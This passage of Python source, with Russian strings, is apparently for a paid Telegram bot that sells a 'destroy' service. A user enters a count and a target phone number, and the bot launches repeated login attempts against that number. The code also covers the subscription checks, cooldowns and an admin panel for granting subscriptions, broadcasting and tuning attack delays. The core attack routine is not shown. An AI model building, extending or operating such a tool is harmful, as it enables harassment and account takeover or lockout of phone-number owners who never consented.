        await prompt_subscription(call.message, 'regular_destroy')
        return
    is_active = await check_subscription(user_id)
    if not is_active:
        await bot.answer_callback_query(call.id, "Ваша подписка не активна! Купите подписку в магазине.")
        return
    if not await can_freeze(user_id):
        await bot.answer_callback_query(call.id, f"Подождите {config.FREEZE_COOLDOWN} секунд перед следующим уничтожением!")
        return
    user_states[user_id] = {'action': 'awaiting_destroy_count'}
    try:
        await bot.edit_message_text(
            f"Уничтожение\n\n"
            f"Введите количество уничтожений (например, 2000):",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Запрошено количество уничтожений от user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при запросе количества уничтожений для user_id={user_id}: {e}")

# Обработка количества уничтожений
@bot.message_handler(func=lambda message: message.from_user.id in user_states and user_states[message.from_user.id]['action'] == 'awaiting_destroy_count')
async def process_destroy_count(message):
    user_id = message.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(message)
        return
    
    try:
        total_sessions = int(message.text.strip())
        if total_sessions <= 0:
            await bot.reply_to(message, "Количество уничтожений должно быть больше 0!")
            logger.warning(f"Неверное количество уничтожений от user_id={user_id}: {message.text}")
            return
        user_states[user_id] = {'action': 'awaiting_destroy_phone', 'total_sessions': total_sessions}
        await bot.reply_to(
            message,
            f"Уничтожение\n\n"
            f"Количество: {total_sessions}\n"
            f"Отправьте номер телефона в формате:\n"
            f"`+1234567890`",
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Запрошен номер телефона для user_id={user_id}, уничтожений={total_sessions}")
    except ValueError:
        await bot.reply_to(message, "Неверный формат! Введите число (например, 2000).")
        logger.warning(f"Неверный формат количества уничтожений от user_id={user_id}: {message.text}")

# Обработка номера телефона
@bot.message_handler(func=lambda message: message.from_user.id in user_states and user_states[message.from_user.id]['action'] == 'awaiting_destroy_phone')
async def process_destroy(message):
    user_id = message.from_user.id
    total_sessions = user_states[user_id]['total_sessions']
    user_states.pop(user_id, None)
    
    if not await check_channel_subscription(user_id):
        await prompt_subscription(message)
        return
    
    logger.info(f"Начало обработки попытки входа для user_id={user_id}, номер={message.text}, попыток={total_sessions}")
    
    try:
        processing_msg = await bot.reply_to(
            message,
            f"Уничтожение начато\n"
            f"Номер: {message.text}\n"
            f"Проверка номера...",
            parse_mode="Markdown"
        )
        logger.info(f"Отправлено начальное сообщение о попытке входа для user_id={user_id}, message_id={processing_msg.message_id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке начального сообщения о попытке входа для user_id={user_id}: {e}")
        return

    try:
        logger.info(f"Проверка формата номера: {message.text}")
        phone_pattern = r'^\+\d{10,15}$'
        match = re.match(phone_pattern, message.text.strip())
        if not match:
            logger.warning(f"Неверный формат номера для user_id={user_id}: {message.text}")
            await bot.edit_message_text(
                "Неверный формат номера телефона! Используйте: +1234567890",
                chat_id=message.chat.id,
                message_id=processing_msg.message_id,
                parse_mode="Markdown"
            )
            return
        
        phone_number = match.group(0)
        logger.info(f"Номер валиден: phone_number={phone_number}")

        logger.info(f"Обновление времени последней попытки для user_id={user_id}")
        await update_last_freeze(user_id)
        logger.info(f"Время последней попытки обновлено")

        logger.info(f"Запуск попытки входа для user_id={user_id}")
        await bot.edit_message_text(
            f"Уничтожение запущено\n"
            f"Номер: {phone_number}\n"
            f"Уничтожений: {total_sessions}\n"
            f"Обработано: 0/{total_sessions} уничтожений",
            chat_id=message.chat.id,
            message_id=processing_msg.message_id,
            parse_mode="Markdown"
        )
        
        await run_destroy(user_id, phone_number, processing_msg.message_id, total_sessions)
            
    except Exception as e:
        logger.error(f"Ошибка в process_destroy для user_id={user_id}: {e}", exc_info=True)
        try:
            await bot.edit_message_text(
                f"Ошибка при запуске уничтожения: {str(e).replace('`', '')[:100]}",
                chat_id=message.chat.id,
                message_id=processing_msg.message_id,
                parse_mode="Markdown"
            )
        except Exception as edit_error:
            logger.error(f"Ошибка при отправке сообщения об ошибке для user_id={user_id}: {edit_error}")

# Возврат в главное меню
@bot.callback_query_handler(func=lambda call: call.data == 'back_to_menu')
async def back_to_menu(call):
    user_id = call.from_user.id
    if not await check_channel_subscription(user_id):
        await prompt_subscription(call.message, 'menu')
        return
    try:
        await bot.edit_message_text(
            f"{config.BOT_NAME} — Главное меню\n\n",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=main_menu
        )
        logger.info(f"Возврат в главное меню для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при возврате в главное меню для user_id={user_id}: {e}")

# Настройка задержек (админ)
@bot.callback_query_handler(func=lambda call: call.data == 'admin_set_delays')
async def admin_set_delays(call):
    user_id = call.from_user.id
    if user_id not in config.ADMINS:
        await bot.answer_callback_query(call.id, "У вас нет доступа!")
        return
    user_states[user_id] = {'action': 'admin_set_delays'}
    try:
        await bot.edit_message_text(
            f"Настройка задержек\n\n"
            f"Текущие настройки:\n"
            f"Уничтожение: {config.FREEZE_DELAY['min']}–{config.FREEZE_DELAY['max']} сек\n"
            f"Задержка между уничтожениями: {config.FREEZE_COOLDOWN} сек\n\n"
            f"Введите тип задержки и значения в формате:\n"
            f"`destroy min max` или `cooldown seconds`\n"
            f"Пример: `destroy 0.5 1.5` или `cooldown 60`",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Запрошены настройки задержек от user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при запросе настроек задержек для user_id={user_id}: {e}")

# Рассылка (админ)
@bot.callback_query_handler(func=lambda call: call.data == 'admin_broadcast')
async def admin_broadcast(call):
    user_id = call.from_user.id
    if user_id not in config.ADMINS:
        await bot.answer_callback_query(call.id, "У вас нет доступа!")
        return
    user_states[user_id] = {'action': 'admin_broadcast'}
    try:
        await bot.edit_message_text(
            "Рассылка\n\n"
            "Введите сообщение для рассылки:",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Запрошено сообщение для рассылки от user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при запросе сообщения для рассылки для user_id={user_id}: {e}")

# Выдача подписки (админ)
@bot.callback_query_handler(func=lambda call: call.data == 'admin_give_sub')
async def admin_give_sub(call):
    user_id = call.from_user.id
    if user_id not in config.ADMINS:
        await bot.answer_callback_query(call.id, "У вас нет доступа!")
        return
    user_states[user_id] = {'action': 'admin_give_sub'}
    try:
        await bot.edit_message_text(
            "Выдача подписки\n\n"
            "Введите ID пользователя и количество дней подписки (через пробел):\n"
            "Пример: `123456789 3650`",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Запрошен ID и срок подписки для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при запросе ID для выдачи подписки для user_id={user_id}: {e}")

# Сброс подписки (админ)
@bot.callback_query_handler(func=lambda call: call.data == 'admin_remove_sub')
async def admin_remove_sub(call):
    user_id = call.from_user.id
    if user_id not in config.ADMINS:
        await bot.answer_callback_query(call.id, "У вас нет доступа!")
        return
    user_states[user_id] = {'action': 'admin_remove_sub'}
    try:
        await bot.edit_message_text(
            "Сброс подписки\n\n"
            "Введите ID пользователя:",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Запрошен ID для сброса подписки для user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при запросе ID для сброса подписки для user_id={user_id}: {e}")

# Статистика (админ)
@bot.callback_query_handler(func=lambda call: call.data == 'admin_stats')
async def admin_stats(call):
    user_id = call.from_user.id
    if user_id not in config.ADMINS:
        await bot.answer_callback_query(call.id, "У вас нет доступа к статистике!")
        return
    try:
        total_users = await count_users()
        subscribed_users = await count_subscribed_users()
        successful_freezes, failed_freezes = await count_freezes()
        
        await bot.edit_message_text(
            f"Статистика бота\n\n"
            f"Всего пользователей: {total_users}\n"
            f"Пользователей с подпиской: {subscribed_users}\n"
            f"Успешных уничтожений: {successful_freezes}\n"
            f"Неуспешных уничтожений: {failed_freezes}",
            call.message.chat.id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=back_markup
        )
        logger.info(f"Отправлена статистика для администратора user_id={user_id}")
    except Exception as e:
        logger.error(f"Ошибка при отправке статистики для user_id={user_id}: {e}")
        await bot.answer_callback_query(call.id, "Ошибка при получении статистики!")

# Обработка админских действий
@bot.message_handler(func=lambda message: message.from_user.id in user_states and user_states[message.from_user.id]['action'] in ['admin_broadcast', 'admin_give_sub', 'admin_remove_sub', 'admin_set_delays'])
async def process_admin_action(message):
    user_id = message.from_user.id
    if user_id not in config.ADMINS:
        await bot.reply_to(message, "У вас нет доступа!")
        return
    action = user_states[user_id]['action']
    user_states.pop(user_id, None)
    
    try:
        if action == 'admin_broadcast':
            async with aiosqlite.connect('users.db', timeout=10) as db:
                cursor = await db.execute("SELECT user_id FROM users")
                users = await cursor.fetchall()
            success_count = 0
            for user in users:
                try:
                    await bot.send_message(user[0], message.text, parse_mode="Markdown")
                    success_count += 1
                    await asyncio.sleep(0.05)
                except Exception as e:
                    logger.error(f"Ошибка при отправке рассылки для user_id={user[0]}: {e}")
            await bot.reply_to(
                message,
                f"Рассылка завершена. Отправлено {success_count} из {len(users)} пользователям.",
                parse_mode="Markdown"
            )
            logger.info(f"Рассылка завершена для user_id={user_id}, отправлено {success_count} сообщений")
        
        elif action == 'admin_give_sub':
            try:
                target_id, days = map(int, message.text.split())
                async with aiosqlite.connect('users.db', timeout=10) as db:
                    await db.execute("INSERT OR IGNORE INTO users (user_id, subscribe) VALUES (?, ?)",
                                    (target_id, "2000-01-01 00:00:00"))
                    cursor = await db.execute("SELECT subscribe FROM users WHERE user_id = ?", (target_id,))
                    current_sub = (await cursor.fetchone())[0]
                    try:
                        current_date = datetime.strptime(current_sub, "%Y-%m-%d %H:%M:%S")
                        new_date = current_date + timedelta(days=days) if current_date > datetime.now() else datetime.now() + timedelta(days=days)
                    except (ValueError, TypeError):
                        new_date = datetime.now() + timedelta(days=days)
                    await db.execute("UPDATE users SET subscribe = ? WHERE user_id = ?",
                                    (new_date.strftime("%Y-%m-%d %H:%M:%S"), target_id))
                    await db.commit()
                await bot.reply_to(
                    message,
                    f"Подписка выдана пользователю {target_id} на {days} дней.",
                    parse_mode="Markdown"
                )
                await bot.send_message(
                    config.LOG_CHAT,
                    f"Выдана подписка\n\n"
                    f"Админ: `{user_id}`\n"
                    f"Пользователь: `{target_id}`\n"
                    f"Срок: {days} дней",
                    parse_mode="Markdown"
                )
                logger.info(f"Подписка выдана для user_id={target_id} на {days} дней админом {user_id}")
            except ValueError:
                await bot.reply_to(message, "Неверный формат! Используйте: `user_id days`")
        
        elif action == 'admin_remove_sub':
            try:
                target_id = int(message.text)
                async with aiosqlite.connect('users.db', timeout=10) as db:
                    await db.execute("UPDATE users SET subscribe = ? WHERE user_id = ?",
                                    ("2000-01-01 00:00:00", target_id))
                    await db.commit()
                await bot.reply_to(
                    message,
                    f"Подписка сброшена для пользователя {target_id}.",
                    parse_mode="Markdown"
                )
                await bot.send_message(
                    config.LOG_CHAT,
                    f"Сброс подписки\n\n"
                    f"Админ: `{user_id}`\n"
                    f"Пользователь: `{target_id}`",
                    parse_mode="Markdown"
                )
                logger.info(f"Подписка сброшена для user_id={target_id} админом {user_id}")
            except ValueError:
                await bot.reply_to(message, "Неверный формат! Введите ID пользователя.")
        
        elif action == 'admin_set_delays':
            try:
                parts = message.text.split()
                if parts[0] == 'destroy' and len(parts) == 3:
                    min_delay, max_delay = map(float, parts[1:])
                    async with aiosqlite.connect('users.db', timeout=10) as db:
                        await db.execute(
                            "UPDATE settings SET freeze_min_delay = ?, freeze_max_delay = ? WHERE id = 1",
                            (min_delay, max_delay)
                        )
                        await db.commit()
                    config.FREEZE_DELAY['min'] = min_delay
                    config.FREEZE_DELAY['max'] = max_delay
                    await bot.reply_to(
                        message,
                        f"Задержки для уничтожений обновлены: {min_delay}–{max_delay} сек",
                        parse_mode="Markdown"
                    )
                    logger.info(f"Задержки обновлены админом {user_id}: freeze={min_delay}–{max_delay}")
                elif parts[0] == 'cooldown' and len(parts) == 2:
                    cooldown = int(parts[1])
                    async with aiosqlite.connect('users.db', timeout=10) as db:
                        await db.execute(
                            "UPDATE settings SET freeze_cooldown = ? WHERE id = 1",
                            (cooldown,)
                        )
                        await db.commit()
                    config.FREEZE_COOLDOWN = cooldown
                    await bot.reply_to(
                        message,
                        f"Кулдаун обновлен: {cooldown} сек",
                        parse_mode="Markdown"
                    )
                    logger.info(f"Кулдаун обновлен админом {user_id}: cooldown={cooldown}")
                else:
                    await bot.reply_to(message, "Неверный формат! Используйте: `destroy min max` или `cooldown seconds`")
            except ValueError:
                await bot.reply_to(message, "Неверный формат значений!")
    except Exception as e:
        logger.error(f"Ошибка при обработке админского действия {action} для user_id={user_id}: {e}")
        await bot.reply_to(message, f"Ошибка: {str(e)[:100]}")

# Запуск бота
async def main():
    await init_db()
    await load_freeze_delays()
    logger.info("Бот запущен")
    await bot.polling(none_stop=True)

if __name__ == "__main__":
    asyncio.run(main())